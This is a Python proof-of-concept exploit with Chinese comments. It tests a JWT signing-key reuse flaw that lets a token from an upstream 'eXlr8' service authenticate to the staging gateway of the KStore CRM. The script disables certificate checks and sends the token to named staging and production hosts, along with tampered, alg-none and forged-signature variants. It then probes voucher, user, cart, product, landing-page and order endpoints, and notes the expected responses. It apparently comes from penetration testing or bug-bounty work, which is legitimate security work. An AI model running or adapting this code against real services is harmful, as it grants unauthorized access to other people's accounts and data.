# KStore CRM stage × 上游 eXlr8：JWT 签名密钥复用 → 跨鉴权域认证绕过
# 适用：stage-platform-kstore-crm.<domain> 与 stage-platform-<upstream>.<domain> 同族部署
# 用法：TOKEN='<上游 JWT>' python3 kstore_crm_stage_upstream_jwt_secret_reuse.py
# 硬性要求：直连（SSL 不校验），不要走本机 mitmproxy

import json, os, ssl, base64, http.client

HOST = "stage-platform-kstore-crm.kstore.global"   # 预发 CRM 网关
PROD = "prod-platform-kstore-crm.kstore.global"    # 对照组：同族生产主机
STORE = "kstore-global"                            # 租户 slug（数字 id 会 404）
TOKEN = os.environ["TOKEN"]                        # 上游 stage-platform-exlr8 签发的有效 JWT

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def R(host, method, path, body=None, token=None, cookie=None, timeout=25):
    """单发请求；返回 (status, raw_bytes)；异常返回 (-1, b'ERR:...')"""
    c = http.client.HTTPSConnection(host, 443, timeout=timeout, context=CTX)
    h = {"User-Agent": UA, "Accept": "application/json",
         "Source": "website", "storeId": STORE}
    if token:
        h["Authorization"] = "Bearer " + token
    if cookie:
        h["Cookie"] = cookie
    d = None
    if body is not None:
        d = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    try:
        c.request(method, path, body=d, headers=h)
        r = c.getresponse()
        raw = r.read()
        st = r.status
        c.close()
        return st, raw
    except Exception as e:
        return -1, ("ERR:" + str(e)).encode()


def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def show(name, st, raw):
    print(f"{name:28s} {st:>4} | {len(raw):>5}B | {raw[:170].decode('utf-8', 'replace')}")


h, p, s = TOKEN.split(".")
pl = json.loads(b64d(p))
print("[*] upstream JWT payload:", pl)

# ---------- 四档鉴权差分 ----------
P = "/v1/users/b2c/vouchers/my"
show("0 no-auth", *R(HOST, "GET", P))                                  # 期望 401/103
show("1 junk-bearer", *R(HOST, "GET", P, token="aaa.bbb.ccc"))         # 期望 401/103（同形）
show("2 upstream-token", *R(HOST, "GET", P, token=TOKEN))              # 期望 200/85  ← 成立
show("3 prod-control", *R(PROD, "GET", P, token=TOKEN))                # 期望 401/111

# ---------- 签名域归属：篡改必挂、原样必通 ----------
pl2 = dict(pl)
pl2["email"] = "tampered@example.invalid"                              # 脱敏占位
pl2["userID"] = "00000000-0000-4000-8000-000000000001"
tampered = f"{h}.{b64e(json.dumps(pl2, separators=(',', ':')).encode())}.{s}"
show("4 tampered-keep-sig", *R(HOST, "GET", P, token=tampered))        # 期望 401/103
none_hdr = b64e(json.dumps({"alg": "none", "typ": "JWT"}).encode())
show("5 alg-none", *R(HOST, "GET", P, token=f"{none_hdr}.{p}."))       # 期望 401/103
show("6 empty-sig", *R(HOST, "GET", P, token=f"{h}.{p}."))             # 期望 401/103
show("7 sig-flip", *R(HOST, "GET", P, token=f"{h}.{p}.{'A' * len(s)}"))  # 期望 401/103
show("8 cookie user-jwt-token", *R(HOST, "GET", P, cookie="user-jwt-token=" + TOKEN))  # 401/103

# ---------- 穿透范围：其它读面 + 写面 handler（空体，不落脏数据） ----------
show("9 GET cart/b2c", *R(HOST, "GET", "/v1/cart/b2c", token=TOKEN))   # 401→405/0
show("10 GET users/b2c/me", *R(HOST, "GET", "/v1/users/b2c/me", token=TOKEN))  # 401→404/106
show("11 PUT products", *R(HOST, "PUT", f"/v1/stores/{STORE}/products", body={}, token=TOKEN))
#   期望 400/803B：回显 CreateOrUpdateStoreProductRequest 的 required 字段
show("12 PUT landing-pages", *R(HOST, "PUT", f"/v1/stores/{STORE}/landing-pages", body={}, token=TOKEN))
#   期望 400/584B：回显 CreateOrUpdateStoreLandingPageReq 的 required 字段
show("13 POST orders/b2c/confirm", *R(HOST, "POST", "/v1/orders/b2c/confirm", body={}, token=TOKEN))
#   期望 404/109B {"error":"order not found: "}
show("14 POST orders/b2c/initiate", *R(HOST, "POST", "/v1/orders/b2c/initiate", body={}, token=TOKEN))
#   期望 401/157B "failed to get user ID from principal..."（身份域不匹配，非守卫拒绝）
show("15 PUT cart/b2c", *R(HOST, "PUT", "/v1/cart/b2c", body={}, token=TOKEN))  # 同上